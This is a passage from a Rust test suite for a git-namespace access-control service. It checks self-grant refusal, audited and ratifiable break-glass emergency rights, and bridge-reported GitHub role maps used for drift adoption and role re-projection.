    ok(&grant(&f, &f.bob, &f.bob.did, "git.repo.maintain", RES).await);
}

#[tokio::test]
async fn repo_adopt_naming_oneself_owner_is_a_self_grant() {
    let f = fixture().await;
    bind_manual(&f).await;
    let out = send(
        &f.vtc.state,
        &f.admin,
        "repo/adopt",
        json!({ "resource": "github.com/acme/gadgets", "owners": [f.admin.did] }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
}

#[tokio::test]
async fn reseat_to_oneself_is_a_self_grant() {
    let f = fixture().await;
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    let ns = bind_manual(&f).await;
    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.admin.did)
        .await
        .unwrap();
    let out = reseat(&f, &dana, &ns, &dana.did).await;
    assert_eq!(code(&out), "git-ns:selfGrantNotAllowed");
}

#[tokio::test]
async fn break_glass_needs_the_bound_step_up_and_then_records_a_flagged_right() {
    let f = carol_admin_fixture().await;
    // No gesture recorded: refused, nothing written.
    let out = send_ver(
        &f.vtc.state,
        &f.carol,
        "right/break-glass",
        "0.2",
        bg_payload("git.repo.own", "github.com/acme/widgets"),
    )
    .await;
    assert!(
        !out.status.is_success(),
        "{}",
        String::from_utf8_lossy(&out.body)
    );
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        !super::rules::owners(
            &snap,
            &repo_id(&snap, "github.com/acme/widgets"),
            super::ops::now()
        )
        .contains(&f.carol.did)
    );

    // With the gesture: recorded at once, flagged, bypassing the
    // elevated_requires_admin stand-in (Carol is no community administrator).
    let body = ok(&break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await);
    let bg = &body["right"]["breakGlass"];
    assert_eq!(bg["by"], json!(f.carol.did));
    assert!(bg["ratifiedBy"].is_null());
    assert!(bg["effectiveAt"].is_null());
    assert!(
        body["right"].get("expiresAt").is_none(),
        "a break-glass never lapses"
    );
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    assert!(
        super::rules::owners(
            &snap,
            &repo_id(&snap, "github.com/acme/widgets"),
            super::ops::now()
        )
        .contains(&f.carol.did)
    );

    // The critical audit row carries the justification and the evidence; the
    // notice to the other administrator (the binder) could not be queued in
    // this fixture, and says so.
    let rows = bg_audit_rows(&f).await;
    assert_eq!(rows.len(), 1);
    let r = &rows[0];
    assert_eq!(r.event, "breakGlass");
    assert!(r.justification.contains("CVE"));
    assert_eq!(r.step_up.as_ref().unwrap().credential_id, "c0ffee");
    assert_eq!(r.entitlement.as_deref(), Some("grantAuthority"));
    assert_eq!(r.undeliverable, vec![f.admin.did.clone()]);
    assert_eq!(
        vtc_audit::AuditEvent::GitNsBreakGlass(r.clone()).severity(),
        vtc_audit::AuditSeverity::Critical
    );

    // The mark is spent: the same document again finds a record, not a gesture.
    let again = ok(&send_ver(
        &f.vtc.state,
        &f.carol,
        "right/break-glass",
        "0.2",
        bg_payload("git.repo.own", "github.com/acme/widgets"),
    )
    .await);
    assert_eq!(again["right"]["breakGlass"]["recordedAt"], bg["recordedAt"]);
    assert_eq!(
        bg_audit_rows(&f).await.len(),
        1,
        "a repeat announces nothing"
    );
}

async fn ratify_as(f: &Fixture, who: &Party, subject: &str, at: Value) -> TrustTaskOutcome {
    send_ver(
        &f.vtc.state,
        who,
        "right/ratify",
        "0.2",
        json!({
            "subject": subject,
            "right": "git.repo.own",
            "resource": "github.com/acme/widgets",
            "breakGlassAt": at,
        }),
    )
    .await
}

fn repo_id(snap: &Snapshot, resource: &str) -> String {
    snap.repo_at(resource).unwrap().id.clone()
}

#[tokio::test]
async fn break_glass_refuses_what_the_actor_could_not_grant_anyone() {
    let f = carol_admin_fixture().await;
    // Bob owns widgets but holds nothing over the namespace.
    let out = break_glass(&f, &f.bob, "git.ns.admin", "github.com/acme").await;
    assert!(
        matches!(
            code(&out).as_str(),
            "git-ns:escalation" | "permissionDenied" | "git-ns:scopeViolation"
        ),
        "{}",
        code(&out)
    );
    // Wrong level.
    let out = break_glass(&f, &f.carol, "git.repo.own", "github.com/acme").await;
    assert_eq!(code(&out), "git-ns:scopeViolation");
}

#[tokio::test]
async fn break_glass_policy_can_disable_or_delay_it() {
    let f = carol_admin_fixture().await;
    let with = |extra: &str| {
        format!(
            r#"package vtc.git_namespace

import rego.v1

settings := {{"maintainer_grants_commit": false, "cascade_on_departure": false, "role_drift": "report", {extra}}}

default decision := {{"effect": "allow"}}
"#
        )
    };
    activate_git_policy(&f, &with(r#""break_glass": "disabled""#)).await;
    let out = break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await;
    assert_eq!(code(&out), "git-ns/right/break-glass:disabled");

    activate_git_policy(&f, &with(r#""break_glass_min_justification_chars": 500"#)).await;
    let out = break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await;
    assert_eq!(code(&out), "git-ns:policyDenied");

    activate_git_policy(&f, &with(r#""break_glass_delay_seconds": 3600"#)).await;
    let body = ok(&break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await);
    assert!(body["right"]["breakGlass"]["effectiveAt"].is_string());
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let id = repo_id(&snap, "github.com/acme/widgets");
    assert!(
        !super::rules::owners(&snap, &id, super::ops::now()).contains(&f.carol.did),
        "a delayed break-glass confers nothing yet"
    );
    // …and is revocable while it waits, by a community administrator.
    ok(&send_ver(
        &f.vtc.state,
        &f.admin,
        "right/revoke",
        "0.4",
        json!({ "subject": f.carol.did, "right": "git.repo.own", "resource": "github.com/acme/widgets" }),
    )
    .await);
    // A policy that denies the action outright is a policy refusal.
    activate_git_policy(&f, &policy_denying("right.breakGlass")).await;
    let out = break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await;
    assert_eq!(code(&out), "git-ns:policyDenied");
}

#[tokio::test]
async fn a_community_administrator_breaks_the_glass_only_on_a_headless_namespace() {
    let f = fixture().await;
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    bind_manual(&f).await;
    let out = break_glass(&f, &dana, "git.ns.admin", "github.com/acme").await;
    assert_eq!(code(&out), "git-ns/right/break-glass:notHeadless");
    assert!(!String::from_utf8_lossy(&out.body).contains(&f.admin.did));

    crate::acl::delete_acl_entry(&f.vtc.state.acl_ks, &f.admin.did)
        .await
        .unwrap();
    let body = ok(&break_glass(&f, &dana, "git.ns.admin", "github.com/acme").await);
    assert_eq!(body["right"]["subject"], json!(dana.did));
    let rows = bg_audit_rows(&f).await;
    assert_eq!(
        rows.last().unwrap().entitlement.as_deref(),
        Some("communityAdministratorHeadless")
    );
}

#[tokio::test]
async fn ratify_is_someone_elses_bound_to_the_break_glass_read() {
    let f = carol_admin_fixture().await;
    let body = ok(&break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await);
    let at = body["right"]["breakGlass"]["recordedAt"].clone();
    assert_eq!(
        code(&ratify_as(&f, &f.carol, &f.carol.did, at.clone()).await),
        "git-ns/right/ratify:selfRatification"
    );
    assert_eq!(
        code(&ratify_as(&f, &f.admin, &f.carol.did, json!("2020-01-01T00:00:00Z")).await),
        "git-ns/right/ratify:recordChanged"
    );
    // Bob owns widgets explicitly and could grant own there — but under the
    // default gate an owner-class grant needs a community administrator.
    let out = ratify_as(&f, &f.bob, &f.carol.did, at.clone()).await;
    assert_eq!(code(&out), "permissionDenied");

    let body = ok(&ratify_as(&f, &f.admin, &f.carol.did, at.clone()).await);
    assert_eq!(
        body["right"]["breakGlass"]["ratifiedBy"],
        json!(f.admin.did)
    );
    assert_eq!(
        code(&ratify_as(&f, &f.admin, &f.carol.did, at).await),
        "git-ns/right/ratify:notBreakGlass"
    );
    let rows = bg_audit_rows(&f).await;
    assert_eq!(rows.last().unwrap().event, "ratified");
}

#[tokio::test]
async fn a_ratifier_whose_own_authority_is_an_unratified_break_glass_is_refused() {
    // With the consent stand-in off, an owner may ratify an owner-class
    // break-glass on their repository — but only through a confirmed right.
    let cfg = GitNsConfig {
        elevated_requires_admin: false,
        ..GitNsConfig::default()
    };
    let f = fixture_with(cfg).await;
    active_repo(&f).await;
    let (dan, erin) = (Party::new(), Party::new());
    seed_acl(&f.vtc.state, &dan.did, VtcRole::Member).await;
    seed_acl(&f.vtc.state, &erin.did, VtcRole::Member).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let scope = Scope::Repo(repo_id(&snap, "github.com/acme/widgets"));
    let mut set = store::get_rights(&f.vtc.state.git_ns, &scope)
        .await
        .unwrap();
    let at = super::ops::now();
    for who in [&dan, &erin] {
        let mut row = super::ops::new_row(&who.did, super::model::Right::RepoOwn, &who.did, true);
        row.break_glass = Some(super::model::BreakGlassMark {
            by: who.did.clone(),
            at,
            justification: "nobody else".into(),
            effective_at: None,
            ratified_by: None,
            ratified_at: None,
        });
        set.rows.push(row);
    }
    store::put_rights(&f.vtc.state.git_ns, &scope, &set)
        .await
        .unwrap();
    let at = json!(super::wire::timestamp(at));
    let out = ratify_as(&f, &dan, &erin.did, at.clone()).await;
    assert_eq!(
        code(&out),
        "permissionDenied",
        "a break-glass cannot confirm a break-glass"
    );
    ok(&ratify_as(&f, &f.bob, &erin.did, at).await);
}

#[tokio::test]
async fn an_unratified_break_glass_never_counts_toward_the_invariants() {
    let f = carol_admin_fixture().await;
    ok(&break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await);
    // Bob is still the last *counting* owner: his resignation is refused
    // even though Carol's break-glass record exists.
    let out = send_ver(
        &f.vtc.state,
        &f.bob,
        "right/revoke",
        "0.4",
        json!({ "subject": f.bob.did, "right": "git.repo.own", "resource": "github.com/acme/widgets" }),
    )
    .await;
    assert_eq!(code(&out), "git-ns:lastOwner");
    // A community administrator with no git right of their own revokes the
    // break-glass; the revocation is audited as one.
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    let body = ok(&send_ver(
        &f.vtc.state,
        &dana,
        "right/revoke",
        "0.4",
        json!({ "subject": f.carol.did, "right": "git.repo.own", "resource": "github.com/acme/widgets", "reason": "not needed" }),
    )
    .await);
    assert!(body["revoked"]["breakGlass"].is_object());
    assert_eq!(bg_audit_rows(&f).await.last().unwrap().event, "revoked");
}

#[tokio::test]
async fn the_break_glass_audience_is_every_other_administrator() {
    let f = carol_admin_fixture().await;
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    let snap = Snapshot::load(&f.vtc.state.git_ns).await.unwrap();
    let ns = snap.namespaces[0].clone();
    let got = super::break_glass::audience(&f.vtc.state, &snap, &ns, &f.carol.did)
        .await
        .unwrap();
    let mut want = vec![f.admin.did.clone(), dana.did.clone()];
    want.sort();
    assert_eq!(
        got, want,
        "community admins and ns admins, never the actor, never a plain member"
    );
    let got = super::break_glass::audience(&f.vtc.state, &snap, &ns, &f.admin.did)
        .await
        .unwrap();
    assert!(got.contains(&f.carol.did) && got.contains(&dana.did) && !got.contains(&f.bob.did));
}

#[tokio::test]
async fn view_0_4_shows_an_unratified_break_glass_to_every_administrator_it_concerns() {
    let f = carol_admin_fixture().await;
    ok(&break_glass(&f, &f.carol, "git.repo.own", "github.com/acme/widgets").await);
    let dana = Party::new();
    seed_acl(&f.vtc.state, &dana.did, VtcRole::Admin).await;
    let dan = Party::new();
    seed_acl(&f.vtc.state, &dan.did, VtcRole::Member).await;
    let flagged = |v: &Value| {
        v["rights"]
            .as_array()
            .unwrap()
            .iter()
            .any(|r| r["breakGlass"]["justification"].is_string())
    };
    // A community administrator with no git right sees it.
    let v = ok(&send_ver(&f.vtc.state, &dana, "view", "0.6", json!({})).await);
    assert!(flagged(&v), "{v}");
    // Bob, owner of the repository, sees it.
    let v = ok(&send_ver(&f.vtc.state, &f.bob, "view", "0.6", json!({})).await);
    assert!(flagged(&v), "{v}");
    // A member with nothing to do with it does not.
    let v = ok(&send_ver(&f.vtc.state, &dan, "view", "0.6", json!({})).await);
    assert!(!flagged(&v), "{v}");
    // 0.2 is no longer served.
    let out = send_ver(&f.vtc.state, &f.bob, "view", "0.2", json!({})).await;
    assert_eq!(code(&out), "unsupportedVersion");

    // The console list: the community administrator and Carol's co-admin read
    // it; a plain member session is refused.
    let bg = json!({ "scope": "administrator", "breakGlass": true });
    let body = ok(&send_v(
        &f.vtc.state,
        &dana,
        <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
        bg.clone(),
    )
    .await);
    assert!(
        body["rights"][0]["breakGlass"]["ratifiedBy"].is_null(),
        "{body}"
    );
    assert_eq!(body["namespaces"][0]["owner"], "acme");
    let out = send_v(
        &f.vtc.state,
        &f.bob,
        <view_wire::Payload as trust_tasks_rs::Payload>::TYPE_URI,
        bg,
    )
    .await;
    assert_eq!(code(&out), view_wire::error_codes::NOT_ADMINISTRATOR.code);
    let body = ok(&send(&f.vtc.state, &f.admin, "right/list", json!({})).await);
    assert!(
        body["rights"]
            .as_array()
            .unwrap()
            .iter()
            .any(|r| r["breakGlass"]["by"] == json!(f.carol.did))
    );
    let act = ok(&send(&f.vtc.state, &f.admin, "activity/list", json!({})).await);
    assert!(
        act["items"]
            .as_array()
            .unwrap()
            .iter()
            .any(|i| i["action"] == "gitNs.right.breakGlass")
    );
}

// ── the bridge's role map (git-ns/bridge/event 0.3) and re-projection ───────

/// A GitHub organisation's ladder.
fn org_ladder() -> Value {
    json!(["read", "triage", "write", "maintain", "admin"])
}

/// `event` as `f`'s bridge reports it, with a GitHub organisation's ladder
/// unless it names one, issued `ago` before now.
async fn report_role_map_from(
    f: &Fixture,
    bridge: &Party,
    ns: &str,
    mut event: Value,
    ago: Duration,
) -> TrustTaskOutcome {
    if event.get("ladder").is_none() {
        event["ladder"] = org_ladder();
    }
    let mut doc: TrustTask<Value> = vta_sdk::trust_task_sign::build_unsigned(
        &uri("bridge/event"),
        json!({ "namespace": ns, "event": event }),
        &bridge.did,
        TEST_VTC_DID,
    )
    .unwrap();
    doc.issued_at = doc
        .issued_at
        .as_ref()
        .map(|t| vta_sdk::tt_time::stamp(t.system_time() - ago));
    let key =
        vta_sdk::trust_task_sign::HolderKey::from_did_key(&bridge.did, &bridge.secret_multibase)
            .unwrap();
    vta_sdk::trust_task_sign::sign_in_place_with(&mut doc, &key)
        .await
        .unwrap();
    let body = serde_json::to_vec(&doc).unwrap();
    dispatch_trust_task_core(&f.vtc.state, &JoinAuthCtx::rest(), &body).await
}

async fn report_role_map(f: &Fixture, ns: &str, event: Value) -> TrustTaskOutcome {
    report_role_map_from(f, &f.bridge_party, ns, event, Duration::ZERO).await
}

/// The default map, as a bridge on a GitHub organisation reports it.
async fn report_default_map(f: &Fixture, ns: &str) {
    ok(&report_role_map(
        f,
        ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" } }),
    )
    .await);
}

/// The `projectRoles` jobs queued for `repo`, oldest first.
async fn role_jobs_for(f: &Fixture, repo: &str) -> Vec<super::bridge::BridgeJob> {
    let mut jobs: Vec<_> = super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .filter(|j| j.kind == super::bridge::JobKind::ProjectRoles && j.payload["repo"] == repo)
        .collect();
    jobs.sort_by_key(|j| j.created_at);
    jobs
}

async fn namespace_now(f: &Fixture, ns: &str) -> super::model::Namespace {
    Snapshot::load(&f.vtc.state.git_ns)
        .await
        .unwrap()
        .namespace(ns)
        .unwrap()
        .clone()
}

#[tokio::test]
async fn a_role_map_report_is_kept_and_its_stale_repositories_are_reprojected() {
    let (f, ns) = drift_fixture(json!([])).await;
    super::bridge::project_roles(&f.vtc.state, false)
        .await
        .unwrap();
    let before = role_jobs_for(&f, RES).await.len();
    ok(&report_role_map(
        &f,
        &ns,
        json!({
            "type": "roleMapReported",
            "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" },
            "repos": [{ "resource": RES, "roleMap": { "own": "admin", "maintain": "admin", "commit": "write" } }],
            "stale": [RES],
        }),
    )
    .await);
    let n = namespace_now(&f, &ns).await;
    assert_eq!(
        super::role_map::source(&n),
        super::role_map::Source::Reported
    );
    let m = super::role_map::for_repo(&n, RES).unwrap();
    assert_eq!(m.commit, super::role_map::ForgeLevel::Write);
    assert!(super::role_map::is_stale(&n, RES));
    let nm = super::role_map::for_namespace(&n).unwrap();
    assert_eq!(nm.commit, super::role_map::ForgeLevel::None);

    // Re-projected without anyone asking: the projector sends it again.
    super::bridge::project_roles(&f.vtc.state, false)
        .await
        .unwrap();
    let jobs = role_jobs_for(&f, RES).await;
    assert_eq!(jobs.len(), before + 1, "{jobs:?}");
    // Its success takes the repository off `stale`.
    let job = jobs.last().unwrap();
    ok(&send(
        &f.vtc.state,
        &f.bridge_party,
        "bridge/result",
        json!({
            "jobId": job.job_id, "outcome": "succeeded",
            "repo": { "resource": RES, "forgeId": "100" },
            "steps": [{ "step": "roles", "outcome": "applied" }],
        }),
    )
    .await);
    assert!(!super::role_map::is_stale(
        &namespace_now(&f, &ns).await,
        RES
    ));
}

#[tokio::test]
async fn a_role_map_report_is_refused_unordered_or_outside_its_namespace() {
    let (f, ns) = drift_fixture(json!([])).await;
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "write", "maintain": "admin", "commit": "none" } }),
    )
    .await;
    assert_eq!(code(&out), "malformedRequest");
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" },
                "stale": ["github.com/beta/tools"] }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" },
                "repos": [{ "resource": "github.com/beta/tools", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" } }] }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    // Nothing was kept: the default map the bridge reported still stands.
    assert_eq!(
        super::role_map::for_namespace(&namespace_now(&f, &ns).await),
        Some(
            super::role_map::RoleMap::new(
                super::role_map::ForgeLevel::Admin,
                super::role_map::ForgeLevel::Maintain,
                super::role_map::ForgeLevel::None
            )
            .unwrap()
        )
    );
    // Only the namespace's own bridge reports it.
    let out = send_v(
        &f.vtc.state,
        &f.stranger,
        &uri("bridge/event"),
        json!({ "namespace": ns, "event": { "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" }, "ladder": org_ladder() } }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
}

#[tokio::test]
async fn drift_adopt_derives_the_right_from_the_bridges_role_map() {
    let (f, ns) = drift_fixture(json!([])).await;
    // Maintainers get `admin` here: a forge `admin` is a maintainer's role.
    ok(&report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" } }),
    )
    .await);
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "admin" }]),
    )
    .await;
    let body = ok(&resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "admin" }),
        "adopt",
    )
    .await);
    assert_eq!(body["right"]["right"], "git.repo.maintain");
}

#[tokio::test]
async fn drift_adopt_refuses_a_role_no_right_projects_to_under_the_map() {
    let (f, ns) = drift_fixture(json!([])).await;
    // Owners get only `maintain`: nothing projects to `admin`.
    ok(&report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "maintain", "maintain": "write", "commit": "none" } }),
    )
    .await);
    report_drift(
        &f,
        &ns,
        json!([{ "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "admin" }]),
    )
    .await;
    let out = resolve(
        &f,
        &f.bob,
        json!({ "type": "roleAdded", "account": carol_acct(), "observed": "admin" }),
        "adopt",
    )
    .await;
    assert_eq!(code(&out), super::drift::NO_MATCHING_RIGHT);
}

#[tokio::test]
async fn reproject_queues_every_repository_for_a_namespace_admin_or_community_admin() {
    let (f, _ns) = drift_fixture(json!([])).await;
    adopt_with_forge_id(&f, "github.com/acme/gadgets", "101").await;
    super::bridge::project_roles(&f.vtc.state, false)
        .await
        .unwrap();
    let before = role_jobs_for(&f, RES).await.len();
    // The community administrator (who is also the binding's admin).
    let body = ok(&send(
        &f.vtc.state,
        &f.admin,
        "roles/reproject",
        json!({ "resource": "github.com/acme", "reason": "role map changed" }),
    )
    .await);
    let mut repos: Vec<String> = serde_json::from_value(body["repos"].clone()).unwrap();
    repos.sort();
    assert_eq!(
        repos,
        vec!["github.com/acme/gadgets".to_string(), RES.to_string()]
    );
    // Queued now, with the complete set, though nothing changed.
    assert_eq!(role_jobs_for(&f, RES).await.len(), before + 1);
    assert!(
        !role_jobs_for(&f, "github.com/acme/gadgets")
            .await
            .is_empty()
    );

    // A namespace admin by explicit record, who is not a community admin.
    ok(&grant(
        &f,
        &f.admin,
        &f.carol.did,
        "git.ns.admin",
        "github.com/acme",
    )
    .await);
    let body = ok(&send(
        &f.vtc.state,
        &f.carol,
        "roles/reproject",
        json!({ "resource": RES }),
    )
    .await);
    assert_eq!(body["repos"], json!([RES]));
}

#[tokio::test]
async fn reproject_is_an_owners_for_their_repository_only_and_refused_without_a_bridge() {
    let (f, ns) = drift_fixture(json!([])).await;
    // Bob owns widgets: he may re-project it…
    let body = ok(&send(
        &f.vtc.state,
        &f.bob,
        "roles/reproject",
        json!({ "resource": RES }),
    )
    .await);
    assert_eq!(body["repos"], json!([RES]));
    // …but not the namespace, nor a repository he does not own, and a
    // caller entitled to nothing is not told whether a name is recorded.
    for resource in ["github.com/acme", "github.com/acme/nothing-here"] {
        let out = send(
            &f.vtc.state,
            &f.bob,
            "roles/reproject",
            json!({ "resource": resource }),
        )
        .await;
        assert_eq!(code(&out), "permissionDenied", "{resource}");
    }
    // Carol holds nothing here.
    let out = send(
        &f.vtc.state,
        &f.carol,
        "roles/reproject",
        json!({ "resource": RES }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    let out = send(
        &f.vtc.state,
        &f.admin,
        "roles/reproject",
        json!({ "resource": "github.com/acme/nothing-here" }),
    )
    .await;
    assert_eq!(code(&out), super::ops::UNKNOWN_REPO);
    let out = send(
        &f.vtc.state,
        &f.admin,
        "roles/reproject",
        json!({ "resource": "github.com/nobody" }),
    )
    .await;
    assert_eq!(code(&out), super::ops::UNKNOWN_NAMESPACE);

    ok(&event(&f, &ns, json!({ "type": "installationRemoved" })).await);
    let out = send(
        &f.vtc.state,
        &f.admin,
        "roles/reproject",
        json!({ "resource": RES }),
    )
    .await;
    assert_eq!(code(&out), super::reproject::NO_FORGE_ACCESS);

    let g = fixture().await;
    let _manual = bind_manual(&g).await;
    let out = send(
        &g.vtc.state,
        &g.admin,
        "roles/reproject",
        json!({ "resource": "github.com/acme" }),
    )
    .await;
    assert_eq!(code(&out), super::reproject::MANUAL_MODE);
}

// ── review of #1736: an unknown role map, report order, the ladder ──────────

fn maintain_adopt() -> Value {
    json!({ "type": "roleAdded", "account": carol_acct(), "observed": "maintain" })
}

fn maintain_drift() -> Value {
    json!([{ "type": "roleAdded", "resource": RES, "account": carol_acct(), "observed": "maintain" }])
}

#[tokio::test]
async fn adopt_is_refused_after_binding_until_the_bridge_reports_its_map() {
    let (f, ns) = drift_fixture_unreported(maintain_drift()).await;
    // Bound, and no report yet: the default is not assumed.
    let out = resolve(&f, &f.bob, maintain_adopt(), "adopt").await;
    assert_eq!(code(&out), super::drift::ROLE_MAP_UNKNOWN);
    let body = ok(&send_v(
        &f.vtc.state,
        &f.admin,
        <namespace_list::Payload as trust_tasks_rs::Payload>::TYPE_URI,
        json!({}),
    )
    .await);
    assert_eq!(body["namespaces"][0]["roleMapSource"], "unknown");
    assert!(body["namespaces"][0].get("roleMap").is_none(), "{body}");
    // The bridge reports the default: now it holds.
    report_default_map(&f, &ns).await;
    let body = ok(&resolve(&f, &f.bob, maintain_adopt(), "adopt").await);
    assert_eq!(body["right"]["right"], "git.repo.maintain");
}

#[tokio::test]
async fn adopt_is_refused_after_the_namespace_changes_bridge_until_the_new_one_reports() {
    let (f, ns) = drift_fixture(maintain_drift()).await;
    // Another bridge now serves the namespace (a reseat of its bridge).
    let new_bridge = Party::new();
    let mut n = namespace_now(&f, &ns).await;
    n.bridge_did = Some(new_bridge.did.clone());
    store::put_namespace(&f.vtc.state.git_ns.ks, &n)
        .await
        .unwrap();
    let out = resolve(&f, &f.bob, maintain_adopt(), "adopt").await;
    assert_eq!(code(&out), super::drift::ROLE_MAP_UNKNOWN);
    // The old bridge's report is not the new one's, whatever its issuedAt.
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" } }),
    )
    .await;
    assert_eq!(code(&out), "permissionDenied");
    // The new bridge reports — earlier than the old report, which it is
    // never compared with.
    ok(&report_role_map_from(
        &f,
        &new_bridge,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" } }),
        Duration::from_secs(30),
    )
    .await);
    let body = ok(&resolve(&f, &f.bob, maintain_adopt(), "adopt").await);
    assert_eq!(body["right"]["right"], "git.repo.maintain");
}

#[tokio::test]
async fn a_role_map_report_issued_before_the_one_held_is_acknowledged_and_ignored() {
    let (f, ns) = drift_fixture(json!([])).await;
    let admin_map = json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" } });
    ok(&report_role_map(&f, &ns, admin_map.clone()).await);
    // An earlier report, arriving late: acknowledged, applied in no part.
    ok(&report_role_map_from(
        &f,
        &f.bridge_party,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "write", "maintain": "write", "commit": "none" }, "stale": [RES] }),
        Duration::from_secs(60),
    )
    .await);
    let n = namespace_now(&f, &ns).await;
    let m = super::role_map::for_namespace(&n).unwrap();
    assert_eq!(m.maintain, super::role_map::ForgeLevel::Admin);
    assert!(!super::role_map::is_stale(&n, RES));
    // A later one replaces it.
    ok(&report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "maintain", "commit": "none" } }),
    )
    .await);
    let m = super::role_map::for_namespace(&namespace_now(&f, &ns).await).unwrap();
    assert_eq!(m.maintain, super::role_map::ForgeLevel::Maintain);
}

#[tokio::test]
async fn a_role_map_report_off_the_forges_ladder_is_refused() {
    let (f, ns) = drift_fixture(json!([])).await;
    // A GitHub organisation has no ladder of `write` alone…
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "write", "maintain": "write", "commit": "none" }, "ladder": ["write"] }),
    )
    .await;
    assert_eq!(code(&out), "malformedRequest");
    // …and a map names only levels on the ladder it reports.
    let out = report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "triage", "commit": "none" }, "ladder": ["read", "write", "maintain", "admin"] }),
    )
    .await;
    assert_eq!(code(&out), "malformedRequest");
}

#[tokio::test]
async fn a_stale_repository_the_vtc_does_not_reproject_is_not_kept() {
    let (f, ns) = drift_fixture(json!([])).await;
    ok(&report_role_map(
        &f,
        &ns,
        json!({ "type": "roleMapReported", "roleMap": { "own": "admin", "maintain": "admin", "commit": "none" },
                "stale": [RES, "github.com/acme/never-recorded"] }),
    )
    .await);
    let n = namespace_now(&f, &ns).await;
    assert_eq!(n.role_map.unwrap().stale, vec![RES.to_string()]);
}

#[tokio::test]
async fn an_unknown_map_weighs_a_maintain_revert_as_revoking_own() {
    // The console reads the impact from the map: with none reported, any
    // role could be the one `own` projects to.
    let (f, ns) = drift_fixture_unreported(maintain_drift()).await;
    let n = namespace_now(&f, &ns).await;
    assert!(super::role_map::revert_takes_ownership(&n, RES, "maintain"));
    report_default_map(&f, &ns).await;
    let n = namespace_now(&f, &ns).await;
    assert!(!super::role_map::revert_takes_ownership(
        &n, RES, "maintain"
    ));
}

// ── a namespace admin gets no forge role (decision 2026-09-25) ──────────────

fn admin_acct() -> Value {
    json!({ "forge": "github.com", "id": "5550777", "login": "admin-a" })
}

/// The `projectRoles` jobs queued so far, newest last.
async fn role_jobs(f: &Fixture) -> Vec<Value> {
    super::bridge::list_jobs(&f.vtc.state.git_ns.jobs_ks)
        .await
        .unwrap()
        .into_iter()
        .filter(|j| j.kind == super::bridge::JobKind::ProjectRoles)
        .map(|j| j.payload)
        .collect()
}

fn desired_right(job: &Value, did: &str) -> Option<String> {
    job["desiredRoles"]
        .as_array()
        .unwrap()
        .iter()
        .find(|r| r["subject"] == did)
        .map(|r| r["right"].as_str().unwrap().to_string())
}

#[tokio::test]
async fn a_namespace_admin_is_projected_at_no_role_and_an_explicit_owner_as_owner() {
    let (f, ns) = drift_fixture(json!([])).await;
    link_account(&f, &ns, &f.admin, "5550777", "admin-a").await;
    link_account(&f, &ns, &f.bob, "9120045", "bob-builds").await;
    super::bridge::project_roles(&f.vtc.state, true)
        .await
        .unwrap();
    let jobs = role_jobs(&f).await;
    // No namespace-level job: nothing projects to the organisation's roles.
    assert!(jobs.iter().all(|j| j.get("repo").is_some()), "{jobs:?}");
    let job = &current_role_job(&f).await;
    // The admin, with no right of their own on `widgets`: `git.ns.admin`,
    // which the bridge maps to no role — not the `own` it implies.
    assert_eq!(
        desired_right(job, &f.admin.did).as_deref(),
        Some("git.ns.admin")
    );
    assert_eq!(
        desired_right(job, &f.bob.did).as_deref(),
        Some("git.repo.own")
    );
    // Carol holds nothing here, so she is not listed.
    assert_eq!(desired_right(job, &f.carol.did), None);

